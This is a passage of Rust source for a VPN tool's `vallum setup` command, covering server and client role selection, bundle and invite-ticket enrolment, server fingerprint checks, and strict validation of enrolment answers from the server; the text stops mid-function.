// SPDX-License-Identifier: Apache-2.0

//! `vallum setup`: one entry point, two roles.
//!
//! A server and a client are the same daemon with different configs, which is
//! the right architecture and the wrong first impression: twenty subcommands
//! and a TOML file before anything works. This asks the one question that
//! decides everything — *what is this machine?* — and then runs exactly the
//! commands that role needs, printing the handoff to the other side.
//!
//! Interactive when a person is at the terminal, plain guidance when not, and
//! never a prompt that a script cannot answer.

use std::io::{BufRead, IsTerminal, Write};
use std::path::PathBuf;

use clap::Args;
use std::path::Path;

use ipnet::IpNet;
use vallum_protocol::Suite;

use crate::commands::import::ImportArgs;
use crate::commands::server::InitArgs;
use crate::{say, Error};

#[derive(Debug, Args)]
pub struct SetupArgs {
    /// This machine accepts clients.
    #[arg(long, conflicts_with = "client")]
    pub server: bool,

    /// This machine connects to a server, from a `.vallum-bundle` file.
    #[arg(long, value_name = "BUNDLE", conflicts_with = "server")]
    pub client: Option<PathBuf>,

    /// Take the defaults and the host changes without asking.
    #[arg(long)]
    pub yes: bool,

    /// The address clients dial. Detected when absent.
    #[arg(long, value_name = "HOST:PORT")]
    pub endpoint: Option<String>,

    /// The tunnel address and prefix.
    #[arg(long, value_name = "CIDR")]
    pub address: Option<String>,

    /// The UDP address to listen on.
    #[arg(long, value_name = "ADDR:PORT", default_value = "0.0.0.0:51820")]
    pub listen: String,

    /// The instance name: the config file stem and the unit instance.
    ///
    /// Defaults to `vallum0` on a server, and to this machine's hostname on a
    /// client enrolled over SSH.
    #[arg(long, value_name = "NAME")]
    pub name: Option<String>,

    /// Enrol this machine from a client config the server wrote.
    ///
    /// The client side of `vallum peer add --client-config-out`: the server
    /// writes a config that names the key file it expects beside it, and this
    /// command is what the device runs once it has both. It finds the key,
    /// places the pair where the unit reads them, installs the service and
    /// proves the tunnel.
    ///
    /// The key never leaves this device, which is the whole point of the file
    /// path - so the device must already have it, and this command says so if
    /// it does not.
    #[arg(long, value_name = "FILE", conflicts_with_all = ["server", "client"])]
    pub client_config: Option<PathBuf>,

    /// Do not install the systemd units; place the files and say how to run it.
    ///
    /// The same switch `vallum server init` has. It is what makes the
    /// receiver usable where there is no systemd - a container, a namespace, or
    /// a machine whose units are managed by something else.
    #[arg(long)]
    pub no_service: bool,

    /// Accept a bundle that carries this client's **private key**.
    ///
    /// A bundle is the one enrolment path where the key existed on another
    /// machine first. Every other path generates it here, so the safe
    /// alternative always exists - which is why a bundle carrying the key is
    /// refused by default rather than warned about.
    #[arg(long)]
    pub allow_shipped_key: bool,

    /// Enrol with a single-use token. Takes the `vallum1-join:…` or
    /// `vallum2-join:…` ticket `vallum peer invite` prints, or a bare
    /// `host:port` together with --invite-id and --token.
    ///
    /// `-` reads the ticket from stdin, which keeps the token it carries out
    /// of `ps` and out of the shell's history.
    #[arg(long, value_name = "TICKET|HOST:PORT|-", conflicts_with_all = ["server", "client"])]
    pub join: Option<String>,

    /// Enrol with a key this device already generated (`vallum keygen`),
    /// instead of generating a fresh one at join time. Required to redeem a
    /// **pinned** invite (`peer invite --public-key`, ADR-0047): the
    /// responder accepts only the key the invite was bound to. The private
    /// half never leaves this machine; it is copied beside the new config.
    #[arg(long, value_name = "FILE", requires = "join")]
    pub key: Option<PathBuf>,

    /// The suite a freshly generated join key is minted under: id (decimal or
    /// `0x` hex) or name (`x25519-sntrup761`, `x25519-mlkem768`, `tri-hybrid`,
    /// `post-lattice`, `post-lattice-dual`, `decaf448-dual`). Must match the server's
    /// key suite — a peer line from a different suite is a config error on the daemon.
    /// Defaults to `post-lattice-dual`; use `post-lattice` for a 0x0004 server,
    /// `decaf448-dual` for a 0x0007 server, or `tri-hybrid` for legacy 0x0003.
    /// Ignored when `--key` supplies an existing key (the key's own suite governs).
    #[arg(long, default_value = crate::keys::DEFAULT_SUITE_NAME, value_name = "ID")]
    pub suite: String,

    /// Set from the global `--allow-insecure-key-permissions` flag by the
    /// dispatcher; not a flag of its own. Governs the `--key` file's mode
    /// check, exactly as `pubkey` and `run` govern theirs.
    #[arg(skip)]
    pub allow_insecure_key_permissions: bool,

    /// The single-use token from `vallum peer invite`, or `-` to read it from
    /// stdin so it stays out of shell history and `ps`.
    #[arg(long, value_name = "TOKEN", requires = "join")]
    pub token: Option<String>,

    /// The invite id from `vallum peer invite` (32 hex characters).
    #[arg(long, value_name = "HEX", requires = "join")]
    pub invite_id: Option<String>,

    /// HTTPS/HTTP API fronting URL for `--join` (e.g. `https://cdn.example.com/_vallum/enroll`)
    /// when UDP enrolment is blocked.
    #[arg(long, value_name = "URL", requires = "join")]
    pub front_url: Option<String>,

    /// Optional HTTP `Host:` header override when enrolling through `--front-url`
    /// (for CDN domain fronting).
    #[arg(long, value_name = "HOST", requires = "front_url")]
    pub front_host: Option<String>,

    /// Refuse unless the server's fingerprint matches this. Printed by
    /// `vallum peer invite`; it is how a client knows it reached the right
    /// server rather than one that answered first.
    ///
    /// It works on the file path too, and there it matters most: a config
    /// copied over email, USB or a chat can be anything, and the fingerprint
    /// is the one thing the operator can check against the server itself.
    #[arg(long, value_name = "FINGERPRINT", requires = "join")]
    pub expect: Option<String>,

    /// The fingerprint to check on the file path. The same value as `--expect`,
    /// but a separate flag, because `--expect` requires `--join` and the file
    /// path has no ticket.
    #[arg(long, value_name = "FINGERPRINT", requires = "client_config")]
    pub expect_server: Option<String>,

    /// On a server, allow devices to enrol with a one-time token (opens UDP
    /// `listen + 1`).
    #[arg(long)]
    pub enroll: bool,

    /// Print every step and change nothing.
    #[arg(long)]
    pub dry_run: bool,

    /// Set by the `vallum join` subcommand's mapping, never by a flag: the
    /// stdin advice in the argv-exposure warning names the command shape the
    /// operator actually typed (`vallum join -` vs `vallum setup --join -`).
    #[arg(skip)]
    pub via_join_command: bool,
}

/// The address plan `vallum setup --server` offers. It must be the same plan
/// `vallum server init` uses (`server::DEFAULT_ADDRESSES`), or the documented
/// install path produces a /24 - 253 addresses - while the documentation
/// claims the /20's 4,094.
const DEFAULT_ADDRESS: &str = "10.7.0.1/20";

/// `vallum setup`.
///
/// # Errors
///
/// Whatever the command it dispatches to fails with.
/// Signpost error when a caller invokes the removed `setup --remote` / `--remote-config` flags.
#[must_use]
pub fn removed_remote_signpost(argv: &[String]) -> Option<&'static str> {
    let mut subcommand_idx = None;
    for (idx, arg) in argv.iter().enumerate().skip(1) {
        if arg == "--" {
            break;
        }
        if !arg.starts_with('-') {
            subcommand_idx = Some(idx);
            break;
        }
    }
    let idx = subcommand_idx?;
    if argv[idx] != "setup" {
        return None;
    }
    for arg in &argv[idx + 1..] {
        if arg == "--" {
            break;
        }
        if arg == "--remote"
            || arg == "--remote-config"
            || arg.starts_with("--remote=")
            || arg.starts_with("--remote-config=")
        {
            return Some(
                "`vallum setup --remote` has been removed (ADR-0060): SSH enrolment crossed trust boundaries by invoking sudo over SSH and pulling a remote config.\n\
                 Use a one-time invite ticket instead: `vallum peer invite <name>` on the server, then `sudo vallum join <ticket>` on the client.\n\
                 Operators composing SSH enrolment in their own trust domain can still use the primitives directly: `vallum keygen`, `vallum peer add --public-key-file`, and `vallum setup --client-config`.",
            );
        }
    }
    None
}

pub fn setup(args: &SetupArgs) -> Result<(), Error> {
    if args.server {
        return as_server(args);
    }
    if let Some(bundle) = &args.client {
        return as_client(bundle, args.dry_run, false, args.allow_shipped_key);
    }
    if let Some(config) = &args.client_config {
        return as_client_config(config, args);
    }
    if let Some(join) = &args.join {
        let ticket = read_ticket_arg(
            join,
            std::io::stdin().lock(),
            stdin_advice(args.via_join_command),
        )?;
        return as_join(&ticket, args);
    }
    if !std::io::stdin().is_terminal() {
        return guidance();
    }
    match ask_role()? {
        Role::Server => as_server(args),
        Role::Client => as_interactive_client(args),
    }
}

/// What the machine is for. The only question that changes everything after it.
enum Role {
    Server,
    Client,
}

fn as_interactive_client(args: &SetupArgs) -> Result<(), Error> {
    say!();
    say!("How will this client enrol with the server?");
    say!("  1) With a one-time invite ticket (`vallum peer invite` on the server)");
    say!("  2) From a .vallum-bundle file (offline / air-gapped)");
    say!();
    loop {
        match prompt("Choose 1 or 2", Some("1"))?.as_str() {
            "1" | "token" | "join" => {
                let ticket = prompt(
                    "Paste the join ticket (`vallum1-join:…` from `vallum peer invite`)",
                    None,
                )?;
                let joined = SetupArgs {
                    client_config: None,
                    allow_shipped_key: false,
                    no_service: false,
                    expect_server: None,
                    server: false,
                    client: None,
                    join: Some(ticket.clone()),
                    key: args.key.clone(),
                    suite: args.suite.clone(),
                    allow_insecure_key_permissions: args.allow_insecure_key_permissions,
                    token: None,
                    invite_id: None,
                    front_url: None,
                    front_host: None,
                    expect: None,
                    enroll: false,
                    endpoint: None,
                    address: None,
                    listen: args.listen.clone(),
                    name: args.name.clone(),
                    yes: args.yes,
                    dry_run: args.dry_run,
                    via_join_command: args.via_join_command,
                };
                return as_join(&ticket, &joined);
            }
            "2" | "bundle" => {
                let bundle = ask_bundle()?;
                return as_client(&bundle, args.dry_run, true, args.allow_shipped_key);
            }
            other => say!("`{other}` is not one of the two. Type 1 or 2."),
        }
    }
}

fn ask_role() -> Result<Role, Error> {
    say!("Vallum — a post-quantum tunnel between two machines.");
    say!();
    say!("What is this machine?");
    say!("  1) A server — other machines connect to it");
    say!("  2) A client — it connects to a server");
    say!();
    loop {
        match prompt("Choose 1 or 2", Some("1"))?.as_str() {
            "1" | "s" | "server" => return Ok(Role::Server),
            "2" | "c" | "client" => return Ok(Role::Client),
            other => say!("`{other}` is not one of the two. Type 1 or 2."),
        }
    }
}

/// Ask whether devices may enrol with a one-time token.
///
/// Asked, not assumed: it opens a second UDP port and runs another root
/// service, which is not something to switch on behind an operator's back.
fn ask_enroll(listen: &str) -> Result<bool, Error> {
    if !std::io::stdin().is_terminal() {
        return Ok(false);
    }
    let port = listen_port(listen).unwrap_or(51820).saturating_add(1);
    say!();
    say!("Devices can join in two ways: you hand them a bundle or SSH to them, or");
    say!("they use a one-time token you print with `vallum peer invite`.");
    say!("The token way needs UDP {port} open and a small responder service.");
    match prompt("Allow token enrolment? (y/N)", Some("n"))?.as_str() {
        "y" | "Y" | "yes" => Ok(true),
        _ => Ok(false),
    }
}

fn as_server(args: &SetupArgs) -> Result<(), Error> {
    let interactive = std::io::stdin().is_terminal() && !args.yes;
    let endpoint = match (&args.endpoint, interactive) {
        (Some(endpoint), _) => Some(endpoint.clone()),
        (None, true) => {
            // Shown, never defaulted: the detected address is usually private,
            // and accepting it silently is how a bundle ends up dialling
            // something only the LAN can reach.
            if let Some(detected) =
                crate::commands::server::detected_endpoint(listen_port(&args.listen)?)
            {
                say!("  this machine's address is {detected} — private if clients are off-LAN");
            }
            loop {
                let answer = prompt("The address clients dial (a public name or IP)", None)?;
                if answer.is_empty() {
                    break None;
                }
                if plausible_endpoint(&answer) {
                    break Some(answer);
                }
                // `1`, or a line that was meant for another prompt, is not a
                // host — and an endpoint is copied into every bundle, so a
                // wrong one is discovered by a client that cannot connect.
                say!("`{answer}` is not an address. Give a name or an IP, like vpn.example.com.");
            }
        }
        (None, false) => None,
    };
    let address = match (&args.address, interactive) {
        (Some(address), _) => address.clone(),
        (None, true) => {
            // A wizard that hands an unvalidated value to `init` and lets the
            // error surface four steps later has not prevented anything.
            loop {
                let answer = prompt("The tunnel address", Some(DEFAULT_ADDRESS))?;
                match answer.parse::<IpNet>() {
                    Ok(_) => break answer,
                    Err(_) => say!("`{answer}` needs a prefix, like {DEFAULT_ADDRESS}. Try again."),
                }
            }
        }
        (None, false) => DEFAULT_ADDRESS.to_owned(),
    };
    let network = address
        .parse::<IpNet>()
        .map(|prefix| prefix.trunc().to_string())
        .unwrap_or_else(|_| address.clone());

    let instance = args.name.clone().unwrap_or_else(|| "vallum0".to_owned());
    let init = InitArgs {
        config: crate::host::paths::config_dir().join(format!("{instance}.toml")),
        name: Some(instance.clone()),
        suite: args.suite.clone(),
        addresses: vec![address.clone()],
        listen: args.listen.clone(),
        endpoint,
        control: None,
        dns: Vec::new(),
        user: None,
        no_nat: false,
        no_firewall: false,
        no_forward: false,
        no_service: false,
        no_host: false,
        dry_run: args.dry_run,
        force: false,
        json: false,
        enroll: args.enroll || (!args.yes && ask_enroll(&args.listen)?),
        // The interactive walk keeps the personal default; service isolation
        // is an explicit choice (`--client-isolation` or the config key).
        client_isolation: false,
        account_tenancy: false,
    };

    if interactive && !args.dry_run {
        say!();
        say!("This will, on this machine:");
        say!("  · generate the server key in /etc/vallum/ (never overwritten)");
        say!("  · write {}", init.config.display());
        say!("  · enable IP forwarding and persist it");
        say!(
            "  · open UDP {} in the host firewall",
            listen_port(&args.listen)?
        );
        say!("  · add the NAT masquerade for {network}");
        say!("  · install and start the vallum@{instance} service");
        say!();
        if !confirm("Do that?", true)? {
            say!("Nothing was changed.");
            return Ok(());
        }
    }

    crate::commands::server::init(&init)?;
    if args.dry_run {
        return Ok(());
    }

    let add_client = if args.yes {
        false
    } else if interactive {
        confirm("Add your first client now?", true)?
    } else {
        false
    };
    if !add_client {
        say!();
        say!("Next: mint a one-time invite ticket here with");
        say!("   sudo vallum peer invite <name>");
        say!("then on the client, run `sudo vallum join <ticket>`.");
        return Ok(());
    }

    let name = prompt("A name for that client", Some("laptop"))?;
    if init.enroll {
        crate::commands::peer::peer(&crate::commands::peer::PeerArgs {
            command: crate::commands::peer::PeerCommand::Invite(
                crate::commands::peer::InviteArgs {
                    name,
                    config: init.config.clone(),
                    public_key: None,
                    public_key_file: None,
                    psk: false,
                    shaping: None,
                    pools: Vec::new(),
                    ttl: 15,
                    seal_aad: None,
                    json: false,
                },
            ),
        })?;
        return Ok(());
    }
    let bundle = PathBuf::from(format!("{name}.vallum-bundle"));
    crate::commands::peer::add_for_setup(&init.config, &name, &bundle)?;

    say!();
    say!(
        "Next: get {} to the client, then run this there:",
        bundle.display()
    );
    say!("   scp {} <user>@<client>:", bundle.display());
    say!("   sudo vallum setup --client {}", bundle.display());
    Ok(())
}

/// The bundle to import: what the operator names, or the only one in sight.
fn ask_bundle() -> Result<PathBuf, Error> {
    // A prompt that asks for a file without saying what it is, where it came
    // from, or what happens next is a riddle, not a question.
    say!("A .vallum-bundle is the one file your server produced when it enrolled");
    say!("this machine. It holds the client's config, its private key, and the");
    say!("server's address — nothing else is needed from the server.");
    say!();
    let found: Vec<PathBuf> = std::fs::read_dir(".")
        .map(|entries| {
            entries
                .flatten()
                .map(|entry| entry.path())
                .filter(|path| {
                    path.extension()
                        .is_some_and(|extension| extension == "vallum-bundle")
                })
                .collect()
        })
        .unwrap_or_default();
    let default = match found.as_slice() {
        [only] => Some(only.display().to_string()),
        _ => None,
    };
    loop {
        let answer = prompt(
            "The .vallum-bundle file the server gave you",
            default.as_deref(),
        )?;
        if answer.is_empty() {
            return Err(Error::Usage(
                "give the path to a .vallum-bundle file, or ask the server for one: \
                 `vallum peer add <name> --ship-key --bundle-out <name>.vallum-bundle`"
                    .to_owned(),
            ));
        }
        let path = PathBuf::from(&answer);
        if path.is_file() {
            return Ok(path);
        }
        say!(
            "`{answer}` does not exist here. On the server it was written by \
             `vallum peer add`, and copied over with `scp`."
        );
        if default.is_some() && answer != default.clone().unwrap_or_default() {
            continue;
        }
        continue;
    }
}

/// What a bundle will actually do, read from the bundle itself.
struct Summary {
    name: String,
    endpoint: String,
    full_tunnel: bool,
    dns: bool,
}

fn summarise(bundle: &std::path::Path) -> Result<Summary, Error> {
    let text = std::fs::read_to_string(bundle).map_err(|source| Error::IoPath {
        action: "read the bundle",
        path: bundle.to_path_buf(),
        source,
    })?;
    let parsed: serde_json::Value = serde_json::from_str(&text)
        .map_err(|error| Error::Usage(format!("{} is not a bundle: {error}", bundle.display())))?;
    let config = parsed
        .get("config")
        .and_then(|config| config.as_str())
        .ok_or_else(|| Error::Usage(format!("{} has no config", bundle.display())))?;
    let line = |key: &str| {
        config
            .lines()
            .find(|line| line.trim_start().starts_with(key))
            .map(|line| line.trim().to_owned())
            .unwrap_or_default()
    };
    let allowed = line("allowed_ips");
    Ok(Summary {
        name: parsed
            .get("name")
            .and_then(|name| name.as_str())
            .unwrap_or("client")
            .to_owned(),
        endpoint: line("endpoint")
            .trim_start_matches("endpoint = ")
            .trim_matches('"')
            .to_owned(),
        full_tunnel: allowed.contains("0.0.0.0/0") || allowed.contains("::/0"),
        dns: config.contains("\ndns = ") || config.starts_with("dns = "),
    })
}

fn as_client(
    bundle: &std::path::Path,
    dry_run: bool,
    interactive: bool,
    allow_shipped_key: bool,
) -> Result<(), Error> {
    let summary = summarise(bundle)?;
    say!();
    say!("{} — {}", bundle.display(), summary.name);
    say!("   server     {}", summary.endpoint);
    say!(
        "   routing    {}",
        if summary.full_tunnel {
            "every destination through the tunnel (a full tunnel)"
        } else {
            "only the prefixes the server routes"
        }
    );
    if summary.dns {
        say!("   DNS        the server's resolver, while the tunnel is up");
    }
    say!();
    say!("Importing it will write the config and its key (0600), and install and");
    say!("start the vallum@{} service.", summary.name);
    if interactive && !confirm("Do that?", true)? {
        say!("Nothing was changed.");
        return Ok(());
    }
    if dry_run {
        say!(
            "would import {} and start the tunnel for it",
            bundle.display()
        );
        return Ok(());
    }
    let root = nix::unistd::Uid::effective().is_root();
    let import = ImportArgs {
        allow_shipped_key,
        bundle: bundle.to_path_buf(),
        output_dir: None,
        force: false,
        // Joining is the client's own act, not a file handed over by a
        // stranger; the report still prints, the refusal does not apply.
        strict: false,
        allow_hooks: false,
        install: root,
    };
    crate::commands::import::import(&import)?;
    say!();
    if root {
        // Installed: the only thing left is to confirm it works.
        say!("Check it with `vallum doctor`, then watch it with `vallum tui`.");
    } else {
        // Not installed: say the one thing `import` did not.
        say!("To run it as a service instead, re-run this with sudo.");
    }
    Ok(())
}

/// What a client config and its key look like on this device, once checked.
#[derive(Debug)]
struct ClientFiles {
    /// The instance name: the config file's stem.
    name: String,
    /// The config's text.
    text: String,
    /// Where the private key is.
    key: PathBuf,
    /// The server's public line, as the peer stanza names it.
    ///
    /// This is the trust anchor the operator carries, so it is the one thing
    /// that can be checked against the server itself.
    server_public_line: Option<String>,
}

/// Check a client config and its key without touching anything.
///
/// The validation is separated from the placement so it can be tested without
/// writing to /etc, and so the one thing that can go wrong - a missing key -
/// is reported before anything is moved.
fn resolve_client_files(path: &Path) -> Result<ClientFiles, Error> {
    let text = std::fs::read_to_string(path).map_err(|source| Error::IoPath {
        action: "read the client config",
        path: path.to_path_buf(),
        source,
    })?;
    let config = vallum_config::Config::load(path).map_err(|error| {
        Error::Usage(format!(
            "{} is not a config Vallum can use: {error}",
            path.display()
        ))
    })?;
    let name = path
        .file_stem()
        .map(|stem| stem.to_string_lossy().into_owned())
        .filter(|stem| !stem.is_empty())
        .unwrap_or_else(|| "vallum0".to_owned());

    // The config names its own key, and the key never leaves this device - so
    // the device is the only party that can have it. If it is not here, the
    // message is the remedy, because there is nothing else the user can do.
    let key = crate::config::resolve_key_path(path, &config.interface.private_key);
    if !key.is_file() {
        return Err(Error::Usage(format!(
            "the config names its private key `{}`, and there is no such file beside it.\n\
             The key never leaves this device, so it has to be made here:\n\
             \n     vallum keygen --output {}\n\
             \n then run this command again.",
            config.interface.private_key.display(),
            key.display(),
        )));
    }

    // The server's public line, from the peer stanza. Taken from the text
    // rather than re-encoded from the parsed key, because the line is what the
    // operator reads off the server and compares.
    let server_public_line = text.split_once("[[peer]]").and_then(|(_, peers)| {
        peers.lines().find_map(|line| {
            let rest = line.trim().strip_prefix("public_key = \"")?;
            rest.split('"').next().map(str::to_owned)
        })
    });

    Ok(ClientFiles {
        name,
        text,
        key,
        server_public_line,
    })
}

/// Enrol this machine from a client config the server wrote.
///
/// This is the receiver the file path never had. Before it, the client side
/// of `peer add --client-config-out` was prose: copy the TOML to
/// /etc/vallum, name the key file exactly as the peer is named, enable two
/// units by hand. Now it is one command.
/// Check a client config's server against a fingerprint the operator was
/// given separately.
///
/// A config that travelled over email, USB or a chat can be anything. The
/// fingerprint is the one thing that can be compared with the server itself,
/// and it is the only trust anchor on the file path that is not simply
/// "whatever this file says".
///
/// Separated from the receiver so the decision is testable without a
/// filesystem or a root.
fn check_server_fingerprint(expect: &str, server_line: Option<&str>) -> Result<String, Error> {
    let server_line = server_line.ok_or_else(|| {
        Error::Usage(
            "the config names no server public line, so there is nothing to check against the \
             fingerprint"
                .to_owned(),
        )
    })?;
    let got = crate::keys::fingerprint(server_line);
    if !got.eq_ignore_ascii_case(expect.trim()) {
        return Err(Error::Precondition(format!(
            "this is not the server you were given a config for.\n\
             \x20 expected {}\n\
             \x20 the config names {}\n\
             Nothing was written. If the server was rebuilt, ask for a new config; \
             if not, treat this as an attack.",
            expect.trim(),
            got
        )));
    }
    Ok(got)
}

fn as_client_config(path: &Path, args: &SetupArgs) -> Result<(), Error> {
    let files = resolve_client_files(path)?;
    let root = nix::unistd::Uid::effective().is_root();
    let name = files.name.clone();

    say!("enrolling `{name}` from {}", path.display());

    // Before anything is written: is this the server the operator meant? A
    // file copied over email, USB or a chat can be anything, and the
    // fingerprint is the one thing that can be checked against the server
    // itself - read it off the server's console, or read it out over a
    // channel you already trust.
    if let Some(expect) = &args.expect_server {
        let got = check_server_fingerprint(expect, files.server_public_line.as_deref())?;
        say!("   ok    server fingerprint {got}");
    }

    if root {
        let directory = crate::host::paths::config_dir().to_path_buf();
        std::fs::create_dir_all(&directory).map_err(|source| Error::IoPath {
            action: "create",
            path: directory.clone(),
            source,
        })?;
        let config_path = directory.join(format!("{name}.toml"));
        let key_path = directory.join(format!("{name}.key"));

        // The key is renamed to sit beside the config, and the config is told
        // the new name: the server named it after the PEER, and the file name
        // is this machine's business.
        let text = vallum_config::with_local_private_key(&files.text, &format!("{name}.key"));
        let text = vallum_config::with_local_fwmark(&text);
        crate::keys::write_private(&config_path, text.as_bytes())?;
        std::fs::copy(&files.key, &key_path).map_err(|source| Error::IoPath {
            action: "copy the private key",
            path: files.key.clone(),
            source,
        })?;
        // The units drop capabilities, so root loses CAP_DAC_OVERRIDE and
        // cannot read a 0600 file owned by anyone else.
        for path in [&config_path, &key_path] {
            let _ = std::os::unix::fs::chown(path, Some(0), Some(0));
        }
        say!("   config     {}", config_path.display());
        say!("   key        {}", key_path.display());
        // The reach pairing that produced this config may have left its
        // migration state beside the source file. Carry it the same way the
        // key rides — the daemon's roaming composition looks for it beside
        // the installed config, and a pairing artifact that dies in staging
        // is roaming silently lost (product ADR-0064, D1).
        let state_source = crate::reach::state::path_for_config(path);
        if state_source.exists() {
            let state_path = directory.join(format!("{name}.reach-state"));
            match std::fs::copy(&state_source, &state_path) {
                Ok(_) => {
                    let _ = std::os::unix::fs::chown(&state_path, Some(0), Some(0));
                    say!("   reach      {}", state_path.display());
                }
                Err(error) => say!(
                    "   warning    could not carry reach state: {error} — roaming stays fail-closed"
                ),
            }
        }
        if args.no_service {
            // The files are placed; the unit is not installed. Where there is
            // no systemd, or the units belong to something else, this is the
            // whole job.
            say!("   service    skipped (--no-service)");
            say!(
                "Run it with `sudo vallum run --config {}`.",
                config_path.display()
            );
            return Ok(());
        }
        crate::commands::server::install_service(&name, false)?;
        let server_address = vallum_config::Config::load(&config_path)
            .ok()
            .and_then(|config| config.peers.first().and_then(|peer| peer.endpoint.clone()));
        prove_tunnel(&name, &config_path, server_address.as_deref());
        say!(
            "Check it with `vallum status --config {}`, then watch it with `vallum tui`.",
            config_path.display()
        );
        return Ok(());
    }

    // Not root: the files stay where they are, and the user is told how to
    // run it - with the config path, not a guess.
    let text = vallum_config::with_local_private_key(&files.text, &format!("{name}.key"));
    let text = vallum_config::with_local_fwmark(&text);
    let config_path = path
        .parent()
        .unwrap_or(Path::new("."))
        .join(format!("{name}.toml"));
    crate::keys::write_private(&config_path, text.as_bytes())?;
    say!("   config     {}", config_path.display());
    say!("   key        {} (this machine only)", files.key.display());
    say!(
        "Run it with `sudo vallum run --config {}`,",
        config_path.display()
    );
    say!("or re-run this with sudo to install it as a service.");
    let _ = args;
    Ok(())
}

/// The six facts a client config may take from a server's enrolment answer.
///
/// Everything else the answer carries is dropped on the floor. This is the
/// extraction half of the round-3 resolution (docs/security-round3-resolution.md,
/// R1): the server is not trusted to write this machine's config, because a
/// config is not just network parameters — `[quick]` hooks are shell commands
/// vallum-quick executes as root, and seccomp/user/carrier/enrolment settings
/// are the server's own business, never a client's. Filtering was rejected
/// because a filter must notice everything dangerous forever and decays
/// silently as the schema grows; extraction cannot decay, because this list
/// is closed: a schema addition is safe by default until someone deliberately
/// adds it here.
#[derive(Debug)]
struct EnrolmentFacts {
    addresses: Vec<String>,
    server_line: String,
    endpoint: String,
    psk: Option<String>,
    dns: Vec<String>,
    shaping: Vec<toml::Value>,
    /// `(zone, server)` for tailnet naming (ADR-0068), when the server's
    /// answer carries the `[names]` section. Absent means the server is older
    /// or runs no naming — the client config then simply omits it too.
    names: Option<(String, String)>,
    /// The mesh board address (ADR-0069), when the server's answer carries
    /// `[mesh] board` — which it does only while the server meshes.
    mesh: Option<String>,
}

/// Read the server's enrolment answer as a config, refuse anything the
/// client template never emits, and extract the six facts.
///
/// Two answers are distinguished. *Off-template* content — hooks, seccomp,
/// a second peer, a carrier — is a hostile-or-broken server and the join
/// refuses before anything is written: the operator must hear about it,
/// because an honest server never sends it. *Template* content is extracted
/// and re-rendered locally, so even the honest server's bytes never touch
/// the disk.
fn extract_enrolment_facts(server_text: &str) -> Result<EnrolmentFacts, Error> {
    // Strict parse, per the project's parser posture: what the client does
    // not understand, it refuses loudly. A newer honest server emitting a
    // field this client predates fails the join rather than silently
    // dropping the field — the remedy is a client upgrade, and the failure
    // says so.
    let parsed: vallum_config::Config = toml::from_str(server_text).map_err(|error| {
        Error::Precondition(format!(
            "the server's answer is not a config this client understands: {error}.\n\
             If the server runs a newer vallum than this machine, upgrade the client; \
             if not, treat the answer as hostile. Nothing was written."
        ))
    })?;
    let raw: toml::Value = toml::from_str(server_text).map_err(|error| {
        Error::Precondition(format!("the server's answer is not TOML: {error}"))
    })?;
    refuse_off_template_answer(&raw)?;

    let interface = &parsed.interface;
    let mut addresses = interface.addresses.clone();
    if let Some(single) = &interface.address {
        if !addresses.contains(single) {
            addresses.push(single.clone());
        }
    }
    if addresses.is_empty() {
        return Err(Error::Precondition(
            "the server's answer carries no interface addresses — a config that cannot \
             route is not an enrolment. Nothing was written."
                .to_owned(),
        ));
    }
    // The addresses are the one extracted value that is pure structure: they
    // must be real CIDRs, because everything downstream — widening, the
    // v4/v6 claim, quick's routes — assumes it.
    for address in &addresses {
        let valid = address.split_once('/').is_some_and(|(host, bits)| {
            host.parse::<std::net::IpAddr>().is_ok()
                && bits.parse::<u8>().is_ok_and(|bits| {
                    let max = if host.contains(':') { 128 } else { 32 };
                    bits <= max
                })
        });
        if !valid {
            return Err(Error::Precondition(format!(
                "the server's answer carries `{address}`, which is not a CIDR address. \
                 Nothing was written."
            )));
        }
    }

    let peer = parsed.peers.first().ok_or_else(|| {
        Error::Precondition(
            "the server's answer names no server peer. Nothing was written.".to_owned(),
        )
    })?;
    // The public line travels under `identity` on current templates; older
    // answers may carry `public_key`. Either is the same fact.
    let server_line = peer
        .identity
        .clone()
        .or_else(|| peer.public_key.clone())
        .ok_or_else(|| {
            Error::Precondition(
                "the server's answer names no server public line. Nothing was written.".to_owned(),
            )
        })?;
    validate_enrolment_server_line(&server_line)?;
    let endpoint = peer.endpoint.clone().ok_or_else(|| {
        Error::Precondition(
            "the server's answer names no endpoint — a server that cannot be reached \
             is not an enrolment. Nothing was written."
                .to_owned(),
        )
    })?;
    validate_enrolment_endpoint(&endpoint)?;
    for dns_ip in &parsed.quick.dns {
        if dns_ip.parse::<std::net::IpAddr>().is_err() {
            return Err(Error::Precondition(format!(
                "the server's answer carries DNS server `{dns_ip}`, which is not an IP address. \
                 Nothing was written."
            )));
        }
    }
    if let Some(psk) = &peer.preshared_key {
        if psk.len() != 64 || !psk.bytes().all(|b| b.is_ascii_hexdigit()) {
            return Err(Error::Precondition(
                "the server's answer carries a malformed preshared_key (expected 64 hex chars). \
                 Nothing was written."
                    .to_owned(),
            ));
        }
    }

    // Shaping entries round-trip as TOML values: they are parsed and clamped
    // machine specifications — never executable — so re-emitting them carries
    // no authority beyond what the schema already bounds. They are extracted
    // raw rather than re-typed because ShapingSpec is deserialize-only.
    let shaping = raw
        .get("peer")
        .and_then(|peers| peers.as_array())
        .and_then(|peers| peers.first())
        .and_then(|first| first.get("shaping"))
        .and_then(|shaping| shaping.as_array())
        .cloned()
        .unwrap_or_default();

    // Tailnet naming (ADR-0068): both values are validated the same way the
    // DNS list is — the server address as a bare IP, the zone as plain DNS
    // characters — because they land in a written config and in the resolver's
    // routing table. A malformed pair refuses the join, not partially: naming
    // that half-exists is a resolution failure mode nobody can diagnose.
    let names = match (&parsed.names.zone, &parsed.names.server) {
        (zone, Some(server)) => {
            if server.parse::<std::net::IpAddr>().is_err() {
                return Err(Error::Precondition(format!(
                    "the server's answer carries names server `{server}`, which is not an IP                      address. Nothing was written."
                )));
            }
            let zone = zone
                .clone()
                .unwrap_or_else(|| "vallum".to_owned())
                .trim_end_matches('.')
                .to_ascii_lowercase();
            let zone_valid = !zone.is_empty()
                && zone.len() <= 253
                && zone.split('.').all(|label| {
                    !label.is_empty()
                        && label.len() <= 63
                        && label
                            .bytes()
                            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
                });
            if !zone_valid {
                return Err(Error::Precondition(format!(
                    "the server's answer carries names zone `{zone}`, which is not a valid                      DNS zone. Nothing was written."
                )));
            }
            Some((zone, server.clone()))
        }
        _ => None,
    };

    // Mesh presence (ADR-0069): the board address is validated as an IP
    // literal with an optional port — nothing else is legitimate, and a
    // board name would be a DNS dependency inside the bootstrap of the
    // very system meant to remove DNS dependencies.
    let mesh = match &parsed.mesh.board {
        Some(board) => {
